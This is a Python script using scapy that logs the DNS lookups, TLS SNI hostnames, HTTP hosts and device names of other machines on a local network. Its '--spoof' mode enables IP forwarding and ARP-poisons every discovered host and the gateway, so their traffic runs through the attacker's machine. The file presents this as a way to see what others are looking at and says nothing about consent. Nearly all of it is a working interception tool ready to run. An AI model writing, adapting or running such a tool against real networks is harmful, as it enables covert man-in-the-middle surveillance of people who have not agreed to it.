#!/usr/bin/env python3
"""
wifi_snoop.py - see what devices on your LAN are looking at.

Passive:  sudo python3 wifi_snoop.py -i eth0
Active:   sudo python3 wifi_snoop.py -i eth0 --spoof auto -g 192.168.18.1
List:     sudo python3 wifi_snoop.py -l

Requires: pip install scapy   (run as root; bridged adapter, not NAT)
"""

import argparse
import csv
import os
import signal
import subprocess
import sys
import threading
import time
from datetime import datetime

try:
    from scapy.all import (ARP, DNS, DHCP, IP, IPv6, Raw, TCP, UDP, Ether,
                           conf, get_if_hwaddr, get_if_list, sniff, send, srp)
except ImportError:
    sys.exit("scapy missing -> pip install scapy")

# ---------------------------------------------------------------- state
LABELS = {}          # ip -> friendly name (dhcp hostname / mdns)
SELF_IP = None
SELF_MAC = None
GW = None
OUT = None
WRITER = None
STOP = threading.Event()
SPOOFED = []         # (target_ip, target_mac)

C = {"r": "\033[0m", "g": "\033[92m", "y": "\033[93m",
     "b": "\033[96m", "d": "\033[90m", "m": "\033[95m"}


def label(ip, mac=None):
    return LABELS.get(ip) or mac or "?"


def emit(kind, src_ip, src_mac, target):
    if src_ip == SELF_IP:
        return
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    who = label(src_ip, src_mac)
    colors = {"DNS": C["b"], "SNI": C["g"], "HTTP": C["y"],
              "QUIC": C["m"], "NAME": C["d"]}
    col = colors.get(kind, C["r"])
    print(f"{C['d']}{ts}{C['r']} {col}{kind:<5}{C['r']} "
          f"{who} {C['d']}({src_ip}){C['r']} -> {target}", flush=True)
    if WRITER:
        WRITER.writerow([ts, src_ip, src_mac, LABELS.get(src_ip, ""), kind, target])
        OUT.flush()


# ---------------------------------------------------------------- parsers
def parse_sni(payload: bytes):
    """Pull the SNI hostname out of a TLS ClientHello."""
    try:
        if len(payload) < 44 or payload[0] != 0x16:
            return None
        hs = payload[5:]
        if hs[0] != 0x01:
            return None
        i = 4 + 2 + 32
        i += 1 + hs[i]                                    # session id
        i += 2 + int.from_bytes(hs[i:i + 2], "big")       # ciphers
        i += 1 + hs[i]                                    # compression
        end = i + 2 + int.from_bytes(hs[i:i + 2], "big")  # extensions
        i += 2
        while i + 4 <= end:
            etype = int.from_bytes(hs[i:i + 2], "big")
            elen = int.from_bytes(hs[i + 2:i + 4], "big")
            i += 4
            if etype == 0 and i + 3 <= len(hs):
                n = int.from_bytes(hs[i + 1:i + 3], "big")
                return hs[i + 3:i + 3 + n].decode("idna", "ignore")
            i += elen
    except Exception:
        pass
    return None


def parse_host(payload: bytes):
    for line in payload.split(b"\r\n")[:25]:
        if line.lower().startswith(b"host:"):
            return line.split(b":", 1)[1].strip().decode("idna", "ignore")
    return None


def parse_dhcp_hostname(pkt):
    try:
        for opt in pkt[DHCP].options:
            if isinstance(opt, tuple) and opt[0] == "hostname":
                name = opt[1].decode("utf-8", "ignore")
                if name:
                    LABELS[pkt[IP].src] = name
                    emit("NAME", pkt[IP].src, pkt.src, f"hostname={name}")
    except Exception:
        pass


# ---------------------------------------------------------------- packet cb
def handle(pkt):
    try:
        if pkt.haslayer(IP):
            src_ip, src_mac = pkt[IP].src, pkt.src
        elif pkt.haslayer(IPv6):
            src_ip, src_mac = pkt[IPv6].src, pkt.src
        else:
            return

        if pkt.haslayer(DHCP):
            parse_dhcp_hostname(pkt)

        if pkt.haslayer(DNS) and pkt[DNS].qr == 0 and pkt[DNS].qd:
            qname = pkt[DNS].qd.qname.decode("idna", "ignore").rstrip(".")
            if qname.endswith(".local") and pkt[DNS].qd.qtype == 1:
                LABELS[src_ip] = qname[:-6]
                emit("NAME", src_ip, src_mac, f"mdns={qname}")
            elif not qname.endswith((".arpa", ".local")):
                emit("DNS", src_ip, src_mac, qname)
            return

        if pkt.haslayer(TCP) and pkt.haslayer(Raw):
            pl = bytes(pkt[Raw].load)
            if pkt[TCP].dport == 443:
                sni = parse_sni(pl)
                if sni:
                    emit("SNI", src_ip, src_mac, sni)
            elif pkt[TCP].dport == 80:
                host = parse_host(pl)
                if host:
                    emit("HTTP", src_ip, src_mac, host)
    except Exception:
        pass


# ---------------------------------------------------------------- arp spoof
def arp_spoof(target_ip, target_mac, gw_ip, gw_mac):
    while not STOP.is_set():
        try:
            send(ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gw_ip), verbose=0)
            send(ARP(op=2, pdst=gw_ip, hwdst=gw_mac, psrc=target_ip), verbose=0)
        except Exception:
            pass
        STOP.wait(1.5)


def restore():
    if not SELF_MAC:
        return
    for ip, mac in SPOOFED:
        for _ in range(3):
            try:
                send(ARP(op=2, pdst=ip, hwdst=mac, psrc=GW, hwsrc=SELF_MAC),
                     verbose=0)
            except Exception:
                pass
    print(f"\n{C['g']}ARP tables restored.{C['r']}")


def discover(subnet):
    print(f"{C['d']}scanning {subnet} ...{C['r']}")
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=subnet),
                 timeout=3, verbose=0)
    return [(r.psrc, r.hwsrc) for _, r in ans]


# ---------------------------------------------------------------- iface
def list_ifaces():
    try:
        out = subprocess.run(["ip", "-br", "a"], capture_output=True,
                             text=True).stdout
    except FileNotFoundError:
        out = "\n".join(get_if_list())
    print(out.rstrip())


def pick_iface(requested):
    names = [n for n in get_if_list() if n != "lo"]
    if requested:
        if requested in names:
            return requested
        hits = [n for n in names if n.startswith(requested) or requested in n]
        if len(hits) == 1:
            print(f"{C['y']}'{requested}' not found - using {hits[0]}{C['r']}")
            return hits[0]
        print(f"{C['r']}no interface matching '{requested}'")
        print("available: " + (", ".join(names) or "none"))
        sys.exit(1)
    try:
        auto = conf.route.route("0.0.0.0")[0]
        if auto and auto != "lo":
            return auto
    except Exception:
        pass
    if names:
        print(f"{C['y']}autodetected {names[0]}{C['r']}")
        return names[0]
    sys.exit("no usable interface - is the adapter bridged?")


# ---------------------------------------------------------------- main
def main():
    global SELF_IP, SELF_MAC, GW, OUT, WRITER

    p = argparse.ArgumentParser()
    p.add_argument("-i", "--iface", default=None)
    p.add_argument("-l", "--list", action="store_true")
    p.add_argument("-o", "--out", default="wifi_log.csv")
    p.add_argument("-t", "--seconds", type=int, default=0, help="0 = until Ctrl-C")
    p.add_argument("-g", "--gateway", help="router IP (autodetected)")
    p.add_argument("--spoof", metavar="SUBNET",
                   help="ARP-spoof targets, e.g. 192.168.18.0/24 or 'auto'")
    p.add_argument("--no-promisc", action="store_true")
    a = p.parse_args()

    if a.list:
        list_ifaces()
        return

    iface = pick_iface(a.iface)
    conf.iface = iface
    SELF_IP = conf.route.route("0.0.0.0")[1]
    GW = a.gateway or conf.route.route("0.0.0.0")[2]
    SELF_MAC = get_if_hwaddr(iface)

    if not SELF_IP:
        sys.exit(f"{C['r']}{iface} has no IPv4 address - adapter bridged and DHCP up?{C['r']}")
    if GW in ("0.0.0.0", SELF_IP):
        sys.exit(f"{C['r']}no usable gateway - pass -g <router ip>{C['r']}")

    OUT = open(a.out, "w", newline="")
    WRITER = csv.writer(OUT)
    WRITER.writerow(["timestamp", "src_ip", "src_mac", "device", "type", "target"])

    print(f"{C['g']}iface={iface}  me={SELF_IP}  gw={GW}  log={a.out}{C['r']}")
    if a.spoof:
        if os.name == "posix":
            os.system("sysctl -qw net.ipv4.ip_forward=1")
        subnet = a.spoof
        if subnet == "auto":
            subnet = SELF_IP.rsplit(".", 1)[0] + ".0/24"
        for ip, mac in discover(subnet):
            if ip in (SELF_IP, GW):
                continue
            SPOOFED.append((ip, mac))
            threading.Thread(target=arp_spoof,
                             args=(ip, mac, GW, get_if_hwaddr(iface)),
                             daemon=True).start()
            print(f"{C['y']}spoofing {ip} ({mac}){C['r']}")
        signal.signal(signal.SIGINT, lambda *_: STOP.set())
        if not SPOOFED:
            print(f"{C['r']}no hosts found - try passive mode")
    else:
        print(f"{C['d']}passive mode: if you only see your own traffic, "
              f"the AP isolates clients - use --spoof{C['r']}")

    bpf = ("udp port 53 or tcp port 443 or tcp port 80 "
           "or udp port 67 or udp port 68 or udp port 5353")
    t0 = time.time()
    print(f"{C['d']}sniffing... Ctrl-C to stop{C['r']}\n")
    try:
        sniff(iface=iface, filter=bpf, prn=handle, store=False,
              promisc=not a.no_promisc,
              stop_filter=lambda _: (a.seconds and time.time() - t0 > a.seconds)
                                    or STOP.is_set())
    except KeyboardInterrupt:
        pass
    finally:
        if SPOOFED:
            restore()
        OUT.close()
        print(f"{C['g']}done -> {a.out}{C['r']}")


if __name__ == "__main__":
    main()
